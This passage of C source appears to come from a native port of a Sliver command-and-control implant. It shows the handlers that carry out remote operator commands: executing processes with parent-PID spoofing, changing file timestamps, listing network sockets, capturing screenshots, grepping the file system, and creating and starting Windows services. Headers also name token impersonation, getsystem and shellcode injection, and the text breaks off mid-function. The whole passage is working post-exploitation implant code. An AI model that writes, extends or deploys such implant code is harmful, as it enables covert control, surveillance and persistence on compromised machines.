  exec_job_t *job;
  sliver_thread_t *thread;

  if (sliver_execute_req_decode(req->data, req->data_len, &ex) != 0) {
    return -1;
  }
  job = (exec_job_t *)calloc(1, sizeof(*job));
  if (job == NULL) {
    return -1;
  }
  (void)snprintf(job->path, sizeof(job->path), "%s", ex.path);
  job->argc = ex.argc;
  for (size_t i = 0; i < ex.argc; ++i) {
    (void)snprintf(job->args[i], sizeof(job->args[i]), "%s", ex.args[i]);
  }
  job->output = ex.output;
  job->env_inherit = ex.env_inherit;
  job->background = ex.background;
  job->ppid = ex.ppid > 0 ? (uint32_t)ex.ppid : 0u;
  job->env_count = ex.env_count;
  for (size_t i = 0; i < ex.env_count; ++i) {
    (void)snprintf(job->env[i].key, sizeof(job->env[i].key), "%s", ex.env[i].key);
    (void)snprintf(job->env[i].value, sizeof(job->env[i].value), "%s", ex.env[i].value);
  }
  (void)snprintf(job->stdout_path, sizeof(job->stdout_path), "%s", ex.stdout_path);
  (void)snprintf(job->stderr_path, sizeof(job->stderr_path), "%s", ex.stderr_path);
  job->envelope_id = req->id;
  thread = sliver_thread_create(execute_worker, job);
  if (thread == NULL) {
    free(job);
    return -1;
  }
  sliver_thread_detach(thread); /* fire and forget: the worker frees its job */
  return 0;
}

static int sliver_rpc_handle_execute_async_entry(const sliver_envelope_t *req,
                                                sliver_buf_t *out) {
  (void)out;
  if (sliver_rpc_execute_async(req) != 0) {
    return -1;
  }
  return -2; /* the worker thread answers with the request envelope id */
}

/* --- Whoami (Windows CurrentTokenOwner) -------------------------------- */
int sliver_rpc_handle_token_owner(const sliver_envelope_t *req, sliver_buf_t *out) {
  char user[256];
  (void)req;
  user[0] = 0;
  /* DOMAIN\user of the token in effect on this thread; the Go implant reports
   * the same shape and it tracks make-token/rev2self. */
  if (sliver_token_owner(user, sizeof(user)) != 0 || user[0] == '\0') {
    if (sliver_username(user, sizeof(user)) != 0) {
      (void)snprintf(user, sizeof(user), "%s", "unknown");
    }
  }
  return sliver_current_token_owner_encode(out, user);
}

/* --- Cp / Mv / Chmod / Chtimes ----------------------------------------- */
/* A Windows path whose separators were eaten before reaching us arrives as
 * "C:Windowswin.ini". Report that clearly instead of a bare copy failure. */
/* Whether a path is malformed in a way only this platform can recognise (`C:foo`) is a platform
 * question; src/platform/<os>/fs.c answers it. */
#define path_looks_mangled(p) sliver_fs_path_looks_mangled(p)

static int handle_cp_entry(const sliver_envelope_t *req, sliver_buf_t *out) {
  char src[1024];
  char dst[1024];
  int64_t written = 0;
  char err[1400];

  if (sliver_src_dst_decode(req->data, req->data_len, src, sizeof(src), dst, sizeof(dst)) != 0) {
    return -1;
  }
  err[0] = 0;
  if (src[0] == 0 || dst[0] == 0) {
    (void)snprintf(err, sizeof(err), "%s", "cp: missing src or dst");
  } else if (path_looks_mangled(src) || path_looks_mangled(dst)) {
    (void)snprintf(err, sizeof(err), "%s",
                   "cp: path separators were lost before the implant saw them; "
                   "escape backslashes (C:\\\\Windows\\\\win.ini)");
  } else if (sliver_fs_copy(src, dst, &written) != 0) {
    char fserr[256];
    (void)sliver_fs_error_message(fserr, sizeof(fserr));
    (void)snprintf(err, sizeof(err), "cp %.600s -> %.600s: %.190s", src, dst, fserr);
  }
  LOG_DEBUG("rpc: cp %s -> %s (%lld bytes)", src, dst, (long long)written);
  return sliver_cp_encode(out, src, dst, written, err);
}

static int handle_mv_entry(const sliver_envelope_t *req, sliver_buf_t *out) {
  char src[1024];
  char dst[1024];
  char err[1400];

  if (sliver_src_dst_decode(req->data, req->data_len, src, sizeof(src), dst, sizeof(dst)) != 0) {
    return -1;
  }
  err[0] = 0;
  if (src[0] == 0 || dst[0] == 0) {
    (void)snprintf(err, sizeof(err), "%s", "mv: missing src or dst");
  } else if (path_looks_mangled(src) || path_looks_mangled(dst)) {
    (void)snprintf(err, sizeof(err), "%s",
                   "mv: path separators were lost before the implant saw them; "
                   "escape backslashes (C:\\\\Windows\\\\win.ini)");
  } else if (sliver_fs_move(src, dst) != 0) {
    char fserr[256];
    (void)sliver_fs_error_message(fserr, sizeof(fserr));
    (void)snprintf(err, sizeof(err), "mv %.600s -> %.600s: %.190s", src, dst, fserr);
  }
  LOG_DEBUG("rpc: mv %s -> %s", src, dst);
  return sliver_mv_encode(out, src, dst, err);
}

static int handle_chmod_entry(const sliver_envelope_t *req, sliver_buf_t *out) {
  char path[1024];
  char mode[32];
  int recursive = 0;
  char err[256];

  if (sliver_chmod_req_decode(req->data, req->data_len, path, sizeof(path), mode, sizeof(mode),
                              &recursive) != 0) {
    /* -1 surfaces as "file operation failed" with no detail; answer with a reason instead. */
    return sliver_path_resp_encode(out, "", "chmod: cannot parse the request (usage: chmod <path> <mode>)");
  }
  /* The console's argument order is `chmod <path> <mode>`; typing it the other way round sends a
   * path in FileMode and a mode in Path. Say so instead of failing inside the platform layer. */
  {
    size_t i;
    int mode_looks_valid = mode[0] != '\0';
    for (i = 0; mode[i] != '\0' && mode_looks_valid != 0; ++i) {
      char c = mode[i];
      if (!((c >= '0' && c <= '9') || c == 'o' || c == 'O' || c == 'x' || c == 'X')) {
        mode_looks_valid = 0;
      }
    }
    if (mode_looks_valid == 0) {
      char hint[1400];
      (void)snprintf(hint, sizeof(hint),
                     "chmod %.600s: FileMode '%.600s' is not a mode (usage: chmod <path> <mode>)", path,
                     mode);
      return sliver_path_resp_encode(out, path, hint);
    }
  }
  err[0] = 0;
  LOG_DEBUG("rpc: chmod path=%s mode=%s recursive=%d", path, mode, recursive);
  if (sliver_fs_chmod(path, mode, recursive) != 0) {
    char fserr[256];
    (void)sliver_fs_error_message(fserr, sizeof(fserr));
    (void)snprintf(err, sizeof(err), "chmod %.*s %.*s: %.*s", (int)(sizeof(err) / 4), path,
                             (int)(sizeof(err) / 4), mode, (int)(sizeof(err) / 4), fserr);
  }
  return sliver_path_resp_encode(out, path, err);
}

static int handle_chtimes_entry(const sliver_envelope_t *req, sliver_buf_t *out) {
  char path[1024];
  int64_t atime = 0;
  int64_t mtime = 0;
  char err[1280];

  if (sliver_chtimes_req_decode(req->data, req->data_len, path, sizeof(path), &atime, &mtime) != 0) {
    return -1;
  }
  err[0] = 0;
  if (sliver_fs_settimes(path, atime, mtime) != 0) {
    char fserr[256];
    (void)sliver_fs_error_message(fserr, sizeof(fserr));
    (void)snprintf(err, sizeof(err), "chtimes %.900s: %.190s", path, fserr);
  }
  return sliver_path_resp_encode(out, path, err);
}

/* --- ifconfig ---------------------------------------------------------- */
static int handle_ifconfig(const sliver_envelope_t *req, sliver_buf_t *out) {
  sliver_iface_t ifs[32];
  int n;

  (void)req;
  n = sliver_net_list(ifs, (int)(sizeof(ifs) / sizeof(ifs[0])));
  LOG_DEBUG("rpc: ifconfig -> %d interface(s)", n);
  return sliver_ifconfig_encode(out, ifs, n > 0 ? n : 0,
                                n < 0 ? "ifconfig: enumeration failed" : NULL);
}

/* --- async wrapper for file operations ---------------------------------- */
typedef struct {
  int kind;
  int64_t envelope_id;
  uint8_t *data;
  size_t len;
} file_job_t;

enum { FILE_JOB_CP = 1, FILE_JOB_MV, FILE_JOB_CHMOD, FILE_JOB_CHTIMES };

static int handle_cp_entry(const sliver_envelope_t *req, sliver_buf_t *out);
static int handle_mv_entry(const sliver_envelope_t *req, sliver_buf_t *out);
static int handle_chmod_entry(const sliver_envelope_t *req, sliver_buf_t *out);
static int handle_chtimes_entry(const sliver_envelope_t *req, sliver_buf_t *out);

static void file_worker(void *arg) {
  file_job_t *job = (file_job_t *)arg;
  sliver_envelope_t env;
  sliver_buf_t resp;
  uint32_t type = 0;
  int rc = -1;

  memset(&env, 0, sizeof(env));
  env.id = job->envelope_id;
  env.data = job->data;
  env.data_len = job->len;
  sliver_buf_init(&resp);

  switch (job->kind) {
    case FILE_JOB_CP:
      type = SLIVER_MSG_CP;
      rc = handle_cp_entry(&env, &resp);
      break;
    case FILE_JOB_MV:
      type = SLIVER_MSG_MV;
      rc = handle_mv_entry(&env, &resp);
      break;
    case FILE_JOB_CHMOD:
      type = SLIVER_MSG_CHMOD;
      rc = handle_chmod_entry(&env, &resp);
      break;
    case FILE_JOB_CHTIMES:
      type = SLIVER_MSG_CHTIMES;
      rc = handle_chtimes_entry(&env, &resp);
      break;
    default:
      break;
  }
  if (rc == 0) {
    if (g_rpc_send != NULL) {
      (void)g_rpc_send(job->envelope_id, type, resp.data, resp.len);
    }
  } else if (type != 0 && g_rpc_send != NULL) {
    /* A failed cp/mv/chmod/chtimes used to produce no reply at all, so the operator
     * saw an RPC timeout instead of the reason. Encode with the message own encoder:
     * a bare Response body is not a valid Cp for the server unmarshal. */
    sliver_buf_t err_buf;
    const char *reason = "file operation failed (see the implant log)";
    int erc = -1;

    sliver_buf_init(&err_buf);
    switch (job->kind) {
      case FILE_JOB_CP:
        erc = sliver_cp_encode(&err_buf, "", "", 0, reason);
        break;
      case FILE_JOB_MV:
        erc = sliver_mv_encode(&err_buf, "", "", reason);
        break;
      default:
        erc = sliver_empty_response_encode(&err_buf, reason);
        break;
    }
    if (erc == 0) {
      (void)g_rpc_send(job->envelope_id, type, err_buf.data, err_buf.len);
      LOG_WARN("rpc: file job %d failed - error reply sent", job->kind);
    }
    sliver_buf_free(&err_buf);
  }
  sliver_buf_free(&resp);
  free(job->data);
  free(job);
}

/* Copies the request and hands the work to a worker thread so a slow copy never
 * stalls the session read loop (the peer keepalive would kill the session). */
static int start_file_job(const sliver_envelope_t *req, int kind) {
  file_job_t *job = (file_job_t *)calloc(1, sizeof(*job));
  sliver_thread_t *th;

  if (job == NULL) {
    return -1;
  }
  job->kind = kind;
  job->envelope_id = req->id;
  job->len = req->data_len;
  if (req->data_len != 0) {
    job->data = (uint8_t *)malloc(req->data_len);
    if (job->data == NULL) {
      free(job);
      return -1;
    }
    memcpy(job->data, req->data, req->data_len);
  }
  th = sliver_thread_create(file_worker, job);
  if (th == NULL) {
    free(job->data);
    free(job);
    return -1;
  }
  sliver_thread_detach(th);
  return 0;
}

static int handle_cp_async(const sliver_envelope_t *req, sliver_buf_t *out) {
  (void)out;
  return start_file_job(req, FILE_JOB_CP) == 0 ? -2 : -1;
}

static int handle_mv_async(const sliver_envelope_t *req, sliver_buf_t *out) {
  (void)out;
  return start_file_job(req, FILE_JOB_MV) == 0 ? -2 : -1;
}

static int handle_chmod_async(const sliver_envelope_t *req, sliver_buf_t *out) {
  (void)out;
  return start_file_job(req, FILE_JOB_CHMOD) == 0 ? -2 : -1;
}

static int handle_chtimes_async(const sliver_envelope_t *req, sliver_buf_t *out) {
  (void)out;
  return start_file_job(req, FILE_JOB_CHTIMES) == 0 ? -2 : -1;
}

/* --- table ------------------------------------------------------------- */
/* --- netstat / mount ---------------------------------------------------- */
static int handle_netstat(const sliver_envelope_t *req, sliver_buf_t *out) {
  sliver_sock_t socks[512];
  int n;

  /* NetstatReq{ bool TCP = 1; bool UDP = 2; bool IP4 = 3; bool IP6 = 5; bool Listening = 6; } */
  int want_tcp = 0;
  int want_udp = 0;
  int want_ip4 = 0;
  int want_ip6 = 0;
  int want_listen = 0;

  {
    sliver_reader_t r;
    uint32_t field, wire;
    if (req != NULL && req->data_len > 0) {
      sliver_reader_init(&r, req->data, req->data_len);
      while (sliver_reader_next(&r, &field, &wire) == 0) {
        if (wire == 0 && (field == 1 || field == 2 || field == 3 || field == 5 || field == 6)) {
          uint64_t v = 0;
          if (sliver_reader_varint(&r, &v) != 0) {
            break;
          }
          if (field == 1) {
            want_tcp = v != 0;
          } else if (field == 2) {
            want_udp = v != 0;
          } else if (field == 3) {
            want_ip4 = v != 0;
          } else if (field == 5) {
            want_ip6 = v != 0;
          } else {
            want_listen = v != 0;
          }
        } else if (sliver_reader_skip(&r, wire) != 0) {
          break;
        }
      }
    }
  }
  n = sliver_net_sockets(socks, (int)(sizeof(socks) / sizeof(socks[0])));
  LOG_DEBUG("rpc: netstat -> %d entries (tcp=%d udp=%d ip4=%d ip6=%d listen=%d)", n, want_tcp,
            want_udp, want_ip4, want_ip6, want_listen);
  if (n > 0) {
    /* Filter in place: the platform layer reports every socket with its protocol and state, and the
     * request decides which families and states the operator asked for. */
    int keep = 0;
    int i;
    for (i = 0; i < n; ++i) {
      const char *proto = socks[i].proto;
      int is_udp = (proto != NULL && strncmp(proto, "udp", 3) == 0);
      int is_tcp = (proto != NULL && strncmp(proto, "tcp", 3) == 0);
      int is6 = (proto != NULL && strstr(proto, "6") != NULL);
      int listening;
      int wanted_family = is6 ? want_ip6 : want_ip4;

      if ((is_udp && !want_udp) || (is_tcp && !want_tcp) || (!is_udp && !is_tcp)) {
        continue;
      }
      if (!wanted_family) {
        continue;
      }
      listening = strcmp(socks[i].state, "LISTEN") == 0;
      if (is_tcp && (want_listen ? !listening : listening)) {
        continue;
      }
      if (keep != i) {
        socks[keep] = socks[i];
      }
      keep++;
    }
    n = keep;
    LOG_DEBUG("rpc: netstat kept %d entries", n);
  }
  if (n < 0) {
    return sliver_netstat_encode(out, socks, 0, "netstat: enumeration failed");
  }
  /* An empty table is a normal answer (the Go implant returns an empty list, not an error), which
   * the console renders as an empty table. */
  return sliver_netstat_encode(out, socks, n, NULL);
}

static int handle_mount(const sliver_envelope_t *req, sliver_buf_t *out) {
  sliver_mount_t mounts[26];
  int n;

  (void)req;
  n = sliver_fs_mounts(mounts, (int)(sizeof(mounts) / sizeof(mounts[0])));
  LOG_DEBUG("rpc: mount -> %d volume(s)", n);
  return sliver_mount_encode(out, mounts, n > 0 ? n : 0,
                             n < 0 ? "mount: enumeration failed" : NULL);
}


/* --- registry handlers (moved to src/rpc/registry_rpc.c, v0.28 W1) --- */


/* --- screenshot / getprivs ---------------------------------------------- */
static int handle_screenshot(const sliver_envelope_t *req, sliver_buf_t *out) {
  uint8_t *data = NULL;
  size_t len = 0;
  int rc;

  (void)req;
  if (sliver_screenshot_capture(&data, &len, (size_t)SLIVER_DOWNLOAD_MAX_BYTES) != 0) {
    return sliver_screenshot_encode(out, NULL, 0, "screenshot: capture failed");
  }
  rc = sliver_screenshot_encode(out, data, len, NULL);
  free(data);
  LOG_DEBUG("rpc: screenshot %u bytes", (unsigned)len);
  return rc;
}



/* --- execute-children --------------------------------------------------- */
static int handle_execute_children(const sliver_envelope_t *req, sliver_buf_t *out) {
  sliver_child_proc_t children[64];
  int n;

  (void)req;
  n = sliver_proc_children(children, 64);
  LOG_DEBUG("rpc: execute-children -> %d", n);
  return sliver_execute_children_encode(out, children, n > 0 ? n : 0,
                                        n < 0 ? "execute-children: enumeration failed" : NULL);
}





/* --- services ----------------------------------------------------------- */


/* --- make-token / getsystem -------------------------------------------- */


/* --- grep: Go-regexp matching, file/directory walk, context lines -------- */
#define GREP_LINE_MAX 1024
#define GREP_MAX_POS 16
#define GREP_MAX_FILES 128
#define GREP_MAX_HITS_PER_FILE 128
#define GREP_MAX_TOTAL_HITS 1024
#define GREP_WALK_MAX_DEPTH 16

typedef struct {
  int64_t line_number;
  char line[GREP_LINE_MAX];
  char before[3][GREP_LINE_MAX];
  int before_count;
  char after[3][GREP_LINE_MAX];
  int after_count;
  int32_t pos_start[GREP_MAX_POS];
  int32_t pos_end[GREP_MAX_POS];
  int pos_count;
} grep_hit_t;

typedef struct {
  char *path;
  grep_hit_t *hits;
  int count;
  int cap;
  int is_binary;
} grep_file_t;

typedef struct {
  const sliver_regex_t *re;
  int recursive;
  int before;
  int after;
  grep_file_t *files;
  int file_count;
  int file_cap;
  int total_hits;
} grep_ctx_t;

static char *grep_strdup(const char *s) {
  size_t n;
  char *p;
  if (s == NULL) {
    return NULL;
  }
  n = strlen(s) + 1;
  p = (char *)malloc(n);
  if (p != NULL) {
    memcpy(p, s, n);
  }
  return p;
}

/* Go's bufio.Scanner marks a file binary when a line is not valid UTF-8. */
static int grep_utf8_valid(const unsigned char *s, size_t n) {
  size_t i = 0;
  while (i < n) {
    unsigned char c = s[i];
    size_t need;
    unsigned int cp;
    size_t k;
    if (c < 0x80) {
      i++;
      continue;
    }
    if ((c & 0xE0) == 0xC0) {
      need = 1;
      cp = c & 0x1F;
    } else if ((c & 0xF0) == 0xE0) {
      need = 2;
      cp = c & 0x0F;
    } else if ((c & 0xF8) == 0xF0) {
      need = 3;
      cp = c & 0x07;
    } else {
      return 0;
    }
    if (i + need >= n + 1) {
      return 0;
    }
    for (k = 1; k <= need; ++k) {
      if (i + k >= n || (s[i + k] & 0xC0) != 0x80) {
        return 0;
      }
      cp = (cp << 6) | (unsigned int)(s[i + k] & 0x3F);
    }
    if (need == 1 && cp < 0x80) return 0;
    if (need == 2 && (cp < 0x800 || (cp >= 0xD800 && cp <= 0xDFFF))) return 0;
    if (need == 3 && (cp < 0x10000 || cp > 0x10FFFF)) return 0;
    i += need + 1;
  }
  return 1;
}

static grep_file_t *grep_add_file(grep_ctx_t *g, const char *path) {
  grep_file_t *f;
  if (g->file_count >= GREP_MAX_FILES) {
    return NULL;
  }
  if (g->file_count == g->file_cap) {
    int ncap = g->file_cap == 0 ? 8 : g->file_cap * 2;
    grep_file_t *nf = (grep_file_t *)realloc(g->files, sizeof(grep_file_t) * (size_t)ncap);
    if (nf == NULL) {
      return NULL;
    }
    g->files = nf;
    g->file_cap = ncap;
  }
  f = &g->files[g->file_count++];
  memset(f, 0, sizeof(*f));
  f->path = grep_strdup(path);
  if (f->path == NULL) {
    g->file_count--;
    return NULL;
  }
  return f;
}

static grep_hit_t *grep_add_hit(grep_ctx_t *g, grep_file_t *f) {
  grep_hit_t *h;
  if (g->total_hits >= GREP_MAX_TOTAL_HITS || f->count >= GREP_MAX_HITS_PER_FILE) {
    return NULL;
  }
  if (f->count == f->cap) {
    int ncap = f->cap == 0 ? 4 : f->cap * 2;
    grep_hit_t *nh;
    if (ncap > GREP_MAX_HITS_PER_FILE) {
      ncap = GREP_MAX_HITS_PER_FILE;
    }
    nh = (grep_hit_t *)realloc(f->hits, sizeof(grep_hit_t) * (size_t)ncap);
    if (nh == NULL) {
      return NULL;
    }
    f->hits = nh;
    f->cap = ncap;
  }
  h = &f->hits[f->count++];
  memset(h, 0, sizeof(*h));
  g->total_hits++;
  return h;
}

static void grep_search_file(grep_ctx_t *g, const char *path) {
  FILE *fp;
  grep_file_t *f;
  char line[GREP_LINE_MAX];
  char ring[3][GREP_LINE_MAX];
  int ring_count = 0;
  int ring_pos = 0;
  int64_t number = 0;
  int pend_idx[GREP_MAX_POS * 8];
  int pend_remain[GREP_MAX_POS * 8];
  int pend_count = 0;
  int pi;

  fp = fopen(path, "rb");
  if (fp == NULL) {
    /* Go's searchPathForPattern keeps unreadable files as a single result with LineNumber -1
     * and the error text as Line. */
    f = grep_add_file(g, path);
    if (f != NULL) {
      grep_hit_t *h = grep_add_hit(g, f);
      if (h != NULL) {
        h->line_number = -1;
        (void)snprintf(h->line, sizeof(h->line), "open %s: cannot read file", path);
      }
    }
    return;
  }
  f = grep_add_file(g, path);
  if (f == NULL) {
    (void)fclose(fp);
    return;
  }
  while (fgets(line, sizeof(line), fp) != NULL) {
    size_t n = strlen(line);
    int text_ok;
    int line_matched = 0;
    int matches = 0;
    int32_t ps[GREP_MAX_POS];
    int32_t pe[GREP_MAX_POS];
    size_t pos = 0;

    number++;
    while (n > 0 && (line[n - 1] == '\n' || line[n - 1] == '\r')) {
      line[--n] = 0;
    }
    text_ok = grep_utf8_valid((const unsigned char *)line, n);
    if (!text_ok) {
      f->is_binary = 1;
    }

    /* Lines that follow a match feed the pending hits' LinesAfter (like Go: this happens before
     * the current line is matched, so a following matching line is also context). */
    for (pi = 0; pi < pend_count;) {
      grep_hit_t *ph = &f->hits[pend_idx[pi]];
      if (g->after > 0 && text_ok && ph->after_count < g->after && ph->after_count < 3) {
        (void)snprintf(ph->after[ph->after_count], sizeof(ph->after[0]), "%s", line);
        ph->after_count++;
      }
      pend_remain[pi]--;
      if (pend_remain[pi] <= 0) {
        pend_idx[pi] = pend_idx[pend_count - 1];
        pend_remain[pi] = pend_remain[pend_count - 1];
        pend_count--;
      } else {
        pi++;
      }
    }

    /* FindAllStringIndex: successive non-overlapping matches on the line. */
    if (g->re != NULL) {
      while (pos <= n && matches < GREP_MAX_POS) {
        size_t ms = 0;
        size_t me = 0;
        int r = sliver_regex_search(g->re, line, n, pos, &ms, &me);
        if (r != 1) {
          break;
        }
        line_matched = 1;
        if (text_ok) {
          ps[matches] = (int32_t)ms;
          pe[matches] = (int32_t)me;
          matches++;
        }
        if (me > ms) {
          pos = me;
        } else {
          pos = ms + 1;
        }
      }
    }

    if (line_matched) {
      grep_hit_t *h = grep_add_hit(g, f);
      if (h != NULL) {
        int i;
        h->line_number = number;
        if (text_ok) {
          (void)snprintf(h->line, sizeof(h->line), "%s", line);
          h->pos_count = matches;
          for (i = 0; i < matches; ++i) {
            h->pos_start[i] = ps[i];
            h->pos_end[i] = pe[i];
          }
          h->before_count = g->before < ring_count ? g->before : ring_count;
          if (h->before_count > 3) {
            h->before_count = 3;
          }
          for (i = 0; i < h->before_count; ++i) {
            int idx = (ring_pos - h->before_count + i + 3 * 4) % 3;
            (void)snprintf(h->before[i], sizeof(h->before[0]), "%s", ring[idx]);
          }
          if (g->after > 0 && pend_count < (int)(sizeof(pend_idx) / sizeof(pend_idx[0]))) {
            pend_idx[pend_count] = f->count - 1;
            pend_remain[pend_count] = g->after;
            pend_count++;
          }
        }
      }
    }

    (void)snprintf(ring[ring_pos], sizeof(ring[0]), "%s", line);
    ring_pos = (ring_pos + 1) % 3;
    if (ring_count < 3) {
      ring_count++;
    }
  }
  (void)fclose(fp);
  (void)ring_count;
}

typedef struct {
  grep_ctx_t *g;
  const char *dir;
  const char *filter;
  int depth;
} grep_walk_t;

static int grep_join_path(const char *dir, const char *name, char *out, size_t cap) {
  size_t dl = strlen(dir);
  if (dl == 0) {
    return snprintf(out, cap, "%s", name) >= (int)cap ? -1 : 0;
  }
  if (dir[dl - 1] == '/' || dir[dl - 1] == '\\') {
    return snprintf(out, cap, "%s%s", dir, name) >= (int)cap ? -1 : 0;
  }
  return snprintf(out, cap, "%s/%s", dir, name) >= (int)cap ? -1 : 0;
}

static int grep_entry_cb(const sliver_dir_entry_t *e, void *vctx) {
  grep_walk_t *w = (grep_walk_t *)vctx;
  grep_ctx_t *g = w->g;
  char full[GREP_LINE_MAX + 300];

  if (strcmp(e->name, ".") == 0 || strcmp(e->name, "..") == 0) {
    return 0;
  }
  if (grep_join_path(w->dir, e->name, full, sizeof(full)) != 0) {
    return 0;
  }
  if (e->is_dir) {
    if (g->recursive && w->depth < GREP_WALK_MAX_DEPTH && e->link[0] == 0) {
      grep_walk_t sub;
      sub.g = g;
      sub.dir = full;
      sub.filter = w->filter;
      sub.depth = w->depth + 1;
      (void)sliver_fs_list(full, grep_entry_cb, &sub);
    }
    return 0;
  }
  if (w->filter[0] != 0 && sliver_path_match(w->filter, e->name) != 1) {
    return 0;
  }
  grep_search_file(g, full);
  return 0;
}

static void grep_walk_dir(grep_ctx_t *g, const char *dir, const char *filter) {
  grep_walk_t w;
  w.g = g;
  w.dir = dir;
  w.filter = filter != NULL ? filter : "";
  w.depth = 0;
  (void)sliver_fs_list(dir, grep_entry_cb, &w);
}

/* Runs the grep for `path`: a file, a directory (recursive or not), or `dir/pattern`. */
static void grep_run(grep_ctx_t *g, const char *path) {
  if (sliver_fs_is_dir(path) == 1) {
    grep_walk_dir(g, path, "");
    return;
  }
  if (sliver_fs_exists(path) != 0) {
    grep_search_file(g, path);
    return;
  }
  {
    /* `dir/filter`: the last component is a glob filter (Go determineDirPathFilter). */
    size_t k;
    const char *sep = NULL;
    for (k = 0; path[k] != 0; ++k) {
      if (path[k] == '/' || path[k] == '\\') {
        sep = path + k;
      }
    }
    if (sep != NULL) {
      char base[GREP_LINE_MAX];
      size_t blen = (size_t)(sep - path) + 1;
      if (blen < sizeof(base)) {
        memcpy(base, path, blen);
        base[blen] = 0;
        if (base[0] == 0) {
          base[0] = '/';
          base[1] = 0;
        }
        if (sliver_fs_is_dir(base) == 1) {
          grep_walk_dir(g, base, sep + 1);
          return;
        }
      }
    }
  }
  /* Nonexistent path: Go's buildFileList fails at os.Open and grep answers with that error. */
  {
    grep_file_t *f = grep_add_file(g, path);
    if (f != NULL) {
      grep_hit_t *h = grep_add_hit(g, f);
      if (h != NULL) {
        h->line_number = -1;
        (void)snprintf(h->line, sizeof(h->line), "open %s: no such file or directory", path);
      }
    }
  }
}

int handle_grep_v2(const sliver_envelope_t *req, sliver_buf_t *out) {
  char pattern[1024];
  char path[1024];
  int recursive = 0;
  int before = 0;
  int after = 0;
  char rerr[128];
  sliver_regex_t *re;
  grep_ctx_t g;
  int i;

  if (sliver_grep_req_decode(req->data, req->data_len, pattern, sizeof(pattern), path, sizeof(path),
                             &recursive, &before, &after) != 0) {
    return -1;
  }
  if (pattern[0] == 0 || path[0] == 0) {
    return sliver_grep_encode(out, path, path, NULL, 0, "grep: missing pattern or path");
  }
  rerr[0] = 0;
  re = sliver_regex_compile(pattern, rerr, sizeof(rerr));
  if (re == NULL) {
    char err[256];
    (void)snprintf(err, sizeof(err), "There was a problem with the supplied search pattern: %s",
                   rerr[0] != 0 ? rerr : "invalid pattern");
    return sliver_grep_encode(out, path, path, NULL, 0, err);
  }
  memset(&g, 0, sizeof(g));
  g.re = re;
  g.recursive = recursive;
  g.before = before > 3 ? 3 : (before < 0 ? 0 : before);
  g.after = after > 3 ? 3 : (after < 0 ? 0 : after);

  grep_run(&g, path);

  {
    int rc = 0;
    const char **files = NULL;
    sliver_grep_file_result_t *res = NULL;
    sliver_grep_hit_t **hit_arrays = NULL;
    int fi;
    if (g.file_count > 0) {
      files = (const char **)calloc((size_t)g.file_count, sizeof(char *));
      res = (sliver_grep_file_result_t *)calloc((size_t)g.file_count, sizeof(*res));
      hit_arrays = (sliver_grep_hit_t **)calloc((size_t)g.file_count, sizeof(*hit_arrays));
      if (files == NULL || res == NULL || hit_arrays == NULL) {
        rc = -1;
      }
    }
    for (fi = 0; rc == 0 && fi < g.file_count; ++fi) {
      grep_file_t *f = &g.files[fi];
      sliver_grep_hit_t *arr = NULL;
      int hi;
      files[fi] = f->path;
      res[fi].count = f->count;
      res[fi].is_binary = f->is_binary;
      if (f->count > 0) {
        arr = (sliver_grep_hit_t *)calloc((size_t)f->count, sizeof(*arr));
        if (arr == NULL) {
          rc = -1;
          break;
        }
        for (hi = 0; hi < f->count; ++hi) {
          grep_hit_t *h = &f->hits[hi];
          int j;
          arr[hi].line_number = h->line_number;
          arr[hi].line = h->line;
          arr[hi].match_start = -1;
          arr[hi].match_end = -1;
          arr[hi].positions_start = h->pos_start;
          arr[hi].positions_end = h->pos_end;
          arr[hi].position_count = h->pos_count;
          arr[hi].before_count = h->before_count;
          for (j = 0; j < h->before_count; ++j) {
            arr[hi].before[j] = h->before[j];
          }
          arr[hi].after_count = h->after_count;
          for (j = 0; j < h->after_count; ++j) {
            arr[hi].after[j] = h->after[j];
          }
        }
        hit_arrays[fi] = arr;
      }
      res[fi].hits = arr;
    }
    if (rc == 0) {
      rc = sliver_grep_encode_files(out, path, files, res, (size_t)g.file_count, NULL);
    }
    for (fi = 0; fi < g.file_count; ++fi) {
      free(hit_arrays != NULL ? hit_arrays[fi] : NULL);
    }
    free(hit_arrays);
    free(res);
    free(files);
    if (rc != 0) {
      sliver_regex_free(re);
      for (i = 0; i < g.file_count; ++i) {
        free(g.files[i].path);
        free(g.files[i].hits);
      }
      free(g.files);
      return -1;
    }
  }

  LOG_DEBUG("rpc: grep %s for %s -> %d file(s), %d hit(s) (recursive=%d)", path, pattern,
            g.file_count, g.total_hits, recursive);
  sliver_regex_free(re);
  for (i = 0; i < g.file_count; ++i) {
    free(g.files[i].path);
    free(g.files[i].hits);
  }
  free(g.files);
  return 0;
}


/* --- registry read-hive (133) ------------------------------------------ */


/* --- spawn-dll (40 -> 41): self-load only (stage C step 1) --------------- */


/* --- v0.22: impersonate (cached token) and create-start service ------- */
/* StartServiceReq { ServiceName=1, ServiceDescription=2, BinPath=3, Arguments=5 } */
int handle_start_service(const sliver_envelope_t *req, sliver_buf_t *out) {
  sliver_reader_t r;
  uint32_t field, wire;
  int rc;
  char name[256];
  char bin_path[512];
  char args[512];
  char description[512];

  name[0] = 0;
  bin_path[0] = 0;
  args[0] = 0;
  description[0] = 0;
  sliver_reader_init(&r, req->data, req->data_len);
  while ((rc = sliver_reader_next(&r, &field, &wire)) == 0) {
    char *dst = NULL;
    size_t cap = 0;
    size_t n = 0;
    const uint8_t *bytes = NULL;
    if (wire == 2) {
      switch (field) {
        case 1: dst = name; cap = sizeof(name); break;
        case 2: dst = description; cap = sizeof(description); break;
        case 3: dst = bin_path; cap = sizeof(bin_path); break;
        case 5: dst = args; cap = sizeof(args); break;
        default: break;
      }
    }
    if (dst == NULL) {
      if (sliver_reader_skip(&r, wire) != 0) {
        return sliver_empty_response_encode(out, "start-service: malformed request");
      }
      continue;
    }
    if (sliver_reader_bytes(&r, &bytes, &n) != 0) {
      return sliver_empty_response_encode(out, "start-service: malformed request");
    }
    if (n >= cap) {
      n = cap - 1;
    }
    memcpy(dst, bytes, n);
    dst[n] = 0;
  }
  if (name[0] == 0 || bin_path[0] == 0) {
    return sliver_empty_response_encode(out, "start-service: ServiceName and BinPath are required");
  }
  if (sliver_service_create_start(name, bin_path, args, description) != 0) {
    return sliver_empty_response_encode(out, "start-service: CreateService/StartService failed");
  }
  LOG_DEBUG("rpc: start-service %s ok", name);
  return sliver_empty_response_encode(out, NULL);
}


/* --- v0.22 W2: RunAs (28 -> 29) and TaskReq (2 -> 2, shellcode injection) ---- */
static int sliver_runas_decode(const void *data, size_t len, char *user, size_t ucap, char *program,
                               size_t pcap, char *args, size_t acap, char *domain, size_t dcap,
